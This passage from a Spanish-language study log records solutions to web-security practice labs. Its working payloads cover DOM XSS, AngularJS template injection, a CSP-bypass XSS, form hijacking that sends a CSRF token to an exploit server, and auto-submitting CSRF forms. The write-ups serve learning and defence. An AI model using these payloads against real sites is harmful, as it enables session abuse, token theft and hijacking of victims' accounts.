Al no coincidir, .get() devolvía null y no pasaba nada. Lección: leer el source EXACTO — el nombre del
parámetro importa carácter a carácter.

**Patrón madre:** sink = atributo href vía jQuery .attr(). Lo controlas directamente → un javascript: URL
ejecuta al hacer clic. Y siempre: confirma el nombre exacto del source (parámetro) en el código.

### Lab: DOM XSS in jQuery selector sink using a hashchange event
**Módulo:** XSS · **Tipo:** DOM-based · **Contexto:** selector jQuery (jQuery 1.8.2) alimentado por location.hash · **Defensa:** ninguna

**Objetivo:** llamar a print() mediante el manejador de hashchange.

**Source → Sink:**
- Source: location.hash → decodeURIComponent(location.hash.slice(1)).
- Sink: $('section.blog-list h2:contains(' + hash + ')') → selector de jQuery.

**Por qué es vulnerable:** el hash va sin sanitizar a $(). En jQuery < 1.9 (aquí 1.8.2), si lo que pasas a
$() contiene <...>, jQuery lo interpreta como HTML y CREA el elemento (ambigüedad selector/HTML). Así,
<img src=1 onerror=print(1)> dentro del selector → jQuery crea un <img> → src=1 falla → onerror → print().

**Por qué el iframe:** el código corre en el handler de hashchange, que SOLO se dispara cuando el hash
CAMBIA después de cargar. Si visitas directamente .../#<img...>, el hash ya está al cargar y hashchange NO
salta. El iframe carga con hash vacío (#), y en onload hace this.src+='<img...>' → cambia el hash tras
cargar → dispara hashchange → ejecuta.

**Payload (exploit server):**
~~~html
<iframe src="https://LAB-ID.web-security-academy.net/#" onload="this.src+='<img src=1 onerror=print(1)>'"></iframe>
~~~
Store → Deliver to victim.

**Patrón madre:** un selector de jQuery en versión vieja es un sink (crea HTML si ve <). Y si el sink vive
en un evento (hashchange), hay que DISPARAR ese evento: el iframe que cambia su propio hash en onload es el
clásico para forzar un hashchange en la víctima.

### 2026-12-21 — XSS: DOM-based / CSTI

### Lab: DOM XSS in AngularJS expression with angle brackets and double quotes HTML-encoded
**Módulo:** XSS · **Tipo:** DOM-based (client-side template injection) · **Contexto:** expresión AngularJS (v1.7.7) · **Defensa:** <> y " HTML-encoded (irrelevante aquí)

**Objetivo:** ejecutar alert() con el input evaluado como expresión de AngularJS.

**Source → Sink:** el search se evalúa como expresión Angular dentro del ng-app → {{7*7}} devuelve 49 (CSTI confirmado).

**Idea clave:** AngularJS 1.7.7 → el sandbox de expresiones se eliminó en 1.6, así que NO hay sandbox que
escapar (nada de charAt/orderBy del 1.4.4). Y como se inyecta una expresión {{...}}, los <> y " encodeados
NO importan: no hacen falta etiquetas HTML.

**Payload (search):** {{$on.constructor('alert(1)')()}}
  - $on → método del scope (una función)
  - $on.constructor → el constructor Function
  - Function('alert(1)')() → crea y ejecuta una función con cuerpo alert(1)

**Patrón madre (ejecución desde cualquier expresión JS):** algo.constructor('código')() = constructor
Function → ejecución arbitraria. En Angular sin sandbox (1.6+), game over directo.

**Lección de método:** para XSS no se lee todo el JS línea a línea — se SONDEA el comportamiento.
Fingerprint (ng-app, versión) + 3 sondas ({{7*7}}, ', <>) dan el contexto y los filtros más rápido que el
código fuente. {{7*7}} → 49 dio más info que todo el rato leyendo. Leer código (dirigido a sinks) se reserva
para DOM de lógica (eval / innerHTML / escapeHTML roto), no para esto.

### 2026-12-23 — XSS: CSP + dangling markup / form hijacking

### Lab: Reflected XSS protected by very strict CSP, with dangling markup attack (Practitioner)
**Módulo:** XSS · **Tipo:** Reflected + form hijacking · **Contexto:** email reflejado en el value de la <input> de /my-account · **Defensa:** CSP estricta (bloquea scripts Y subrecursos externos)

**Objetivo:** exfiltrar el token CSRF de la víctima y usarlo para cambiar su email a hacker@evil-user.net.

**Por qué no sirve el XSS normal ni el dangling clásico:**
- La CSP bloquea ejecución de JS → nada de alert/onerror. El objetivo es EXFILTRAR, no ejecutar.
- La CSP también bloquea subrecursos externos → el dangling clásico (<img src=//atacante?) también muere.
- La técnica oficial (<base target='> + window.name) dejó de funcionar en Chrome (mitigación), y el bot usa Chrome.

**Técnica que funciona (Community, sin Collaborator): FORM HIJACKING.**
- El email reflejado va en el value de la <input>; justo después está el <input> del token CSRF.
- Payload (en ?email=): cierro el form original y abro uno NUEVO con action a mi exploit server:
    "></form><form action=https://EXPLOIT/exploit><button>Click me</button>
  → el <input csrf> queda DENTRO de mi form. Al pulsar el botón (GET), el token viaja en la query al exploit server.
- El vector debe llevar la palabra "Click" para que el bot lo pulse.

**Dos pasos (exploit server de dos fases):**
  1. Sin ?csrf → redirige a la víctima al lab con el form hijacking.
  2. Con ?csrf → usa el token para auto-enviar un POST a /my-account/change-email (email=hacker@evil-user.net).

**Body del exploit server:**
~~~html
<script>
const p = new URLSearchParams(location.search);
if (p.has('csrf')) {
  const f = document.createElement('form');
  f.method = 'POST';
  f.action = 'https://LAB/my-account/change-email';
  f.innerHTML = '<input name="email" value="hacker@evil-user.net"><input name="csrf" value="'+p.get('csrf')+'">';
  document.documentElement.appendChild(f);
  f.submit();
} else {
  location = 'https://LAB/my-account?email=[form hijacking url-encoded, action=.../exploit]';
}
</script>
~~~

**Errores/lecciones por el camino:**
1. Instancias que se regeneran entre días → los IDs cambian. "Sospecha del entorno" (patrón OAuth).
2. El lab y el exploit server tienen IDs DISTINTOS a propósito; NO forzarlos a coincidir.
3. El action del form debe apuntar a la MISMA ruta donde se sirve el script (File = /exploit). Si postea a /
   pero el script está en /exploit → bucle, no dispara el Paso 2.
4. document.body es null en una página que es solo <script> → usar document.documentElement.appendChild.
5. El payload va en ?email= de la URL, no en el campo del form (que valida con el @).
6. El bot tarda en ejecutar toda la cadena → esperar antes de dar algo por fallido.

**Patrón madre:** CSP estricta → no ejecutas, exfiltras. Si el dangling por subrecurso está bloqueado, el
FORM HIJACKING (cerrar el form y reabrir uno tuyo que captura el token) lo sortea: un envío de formulario no
es un subrecurso. Y robar un token suele ser el paso 1 de 2 — luego se USA.

### Lab: Reflected XSS protected by CSP, with CSP bypass (Expert)
**Módulo:** XSS · **Tipo:** Reflected · **Contexto:** CSP controlable desde un parámetro · **Defensa:** CSP (script-src 'self') — bypaseada

**Objetivo:** ejecutar alert() saltándose la CSP. (Solo en Chrome.)

**La grieta:** la cabecera CSP se construye metiendo el parámetro token dentro del report-uri:
  ...; script-src 'self'; ...; report-uri /csp-report?token=[TU_TOKEN]
Como el token va al final y las directivas se separan por ';', inyectando un ';' terminas el report-uri y
añades una directiva nueva a tu gusto.

**El truco (Chrome-only):** script-src-elem 'unsafe-inline'. En Chrome, script-src-elem tiene prioridad sobre
script-src para las etiquetas <script>. Añadiéndola, tu <script> inline se ejecuta pese al script-src 'self'.

**Ataque (dos parámetros):**
  - search = <script>alert(1)</script>          (el XSS reflejado)
  - token  = ;script-src-elem 'unsafe-inline'    (debilita la CSP)
  URL: /?search=<script>alert(1)</script>&token=;script-src-elem 'unsafe-inline'

**Herramienta:** Repeater CONFIRMA que la CSP acepta la directiva inyectada (ves la cabecera cambiada), pero
NO ejecuta JS → el alert se dispara cargando la URL en Chrome.

**Patrón madre:** contra una CSP, lee la política y busca si alguna parte es controlable por ti. Si puedes
inyectar en la CSP, no la rompes de frente: le AÑADES una directiva que la debilita. Conocer las directivas
y sus precedencias es el arma.

<a id="mod-csrf"></a>

### 2026-12-25 — CSRF

### Lab: CSRF vulnerability with no defenses
**Módulo:** CSRF · **Nivel:** Apprentice · **Defensa:** ninguna

**Objetivo:** cambiar el email de la víctima mediante CSRF, sin ninguna protección.

**Idea clave:** el endpoint change-email (POST) no valida nada (ni token CSRF, ni SameSite, ni Referer), así
que una página externa puede enviar el formulario en nombre de la víctima (sus cookies viajan solas).

**PoC (exploit server):**
~~~html
<form action="https://LAB/my-account/change-email" method="POST">
  <input type="hidden" name="email" value="pwned@evil-user.net">
</form>
<script>document.forms[0].submit();</script>
~~~
El form se auto-envía al cargar → la víctima logueada cambia su email sin saberlo.

**Errores por el camino:** placeholders de la doc — vulnerable-website.com (dominio real) y /email/change
(el endpoint real era /my-account/change-email). Lección: verifica el action y los name reales del formulario
objetivo, no copies el ejemplo genérico.

**Patrón madre:** CSRF = conseguir que el navegador de la víctima envíe una petición de cambio de estado CON
sus cookies, desde un sitio que tú controlas. Si el endpoint no verifica el origen (token/SameSite/Referer),
un form auto-enviado basta.

### 📆 2026-12-27 — CSRF (bypass de validación de token)

### Lab: CSRF where token validation depends on request method
**Módulo:** CSRF · **Nivel:** Practitioner · **Defensa:** token CSRF validado SOLO en POST

**Objetivo:** cambiar el email de la víctima saltándose la validación del token.

**Idea clave:** el servidor valida el token CSRF en POST, pero NO en GET. Cambias el método a GET y el token
deja de comprobarse → no necesitas token.

**PoC (exploit server):** form SIN method (→ GET por defecto) y SIN token, solo el email:
~~~html
<form action="https://LAB-ID.web-security-academy.net/my-account/change-email">
  <input type="hidden" name="email" value="pwned@evil.net">
</form>
<script>document.forms[0].submit();</script>
~~~
→ GET /my-account/change-email?email=... sin csrf → cambia el email.

**Errores por el camino (reconocidos):**
1. Dejé el token CSRF en el form → justo lo que NO hace falta (el truco es que GET no lo valida).
2. Olvidé mi lab-ID real en el action → "recurso no encontrado" al enviar.

**Patrón madre:** si una protección CSRF solo se aplica a un método (POST), prueba el OTRO (GET). Muchas
validaciones se saltan cambiando el verbo HTTP. Y siempre: dominio real + sin token en el bypass. Un 404 =
revisa la URL antes que la lógica.
### 2026-12-29 — CSRF (bypass de validación de token)

### Lab: CSRF where token validation depends on token being present
**Módulo:** CSRF · **Nivel:** Practitioner · **Defensa:** token validado SOLO si está presente

**Objetivo:** cambiar el email de la víctima omitiendo el token.

**Idea clave:** el servidor solo valida el token CSRF si viene en la petición. Si lo OMITES por completo, no
hay nada que validar → pasa. (Distinto del anterior, que era POST→GET; aquí es quitar el token.)

**PoC (exploit server):** form POST sin campo csrf, con auto-submit:
~~~html
<form action="https://LAB/my-account/change-email" method="POST">
  <input type="hidden" name="email" value="pwned@normal-user.net">
</form>
<script>document.forms[0].submit();</script>
~~~

**Lección (de proceso):** la primera versión (con auto-submit) ya era correcta; al no ver el solved al
instante la muté (metí botón, quité el script) y la empeoré. El bot no pulsa botones → necesita
document.forms[0].submit(). No mutes una solución correcta por impaciencia: verifica el PROCESO (¿entregué?,
¿esperé?) antes de cambiar el método.

**Patrón madre:** familia de bypass de token CSRF — a veces se salta cambiando el método (POST→GET), a veces
omitiendo el token del todo. El PoC base (form auto-enviado) es el mismo; cambia qué debilidad explotas.
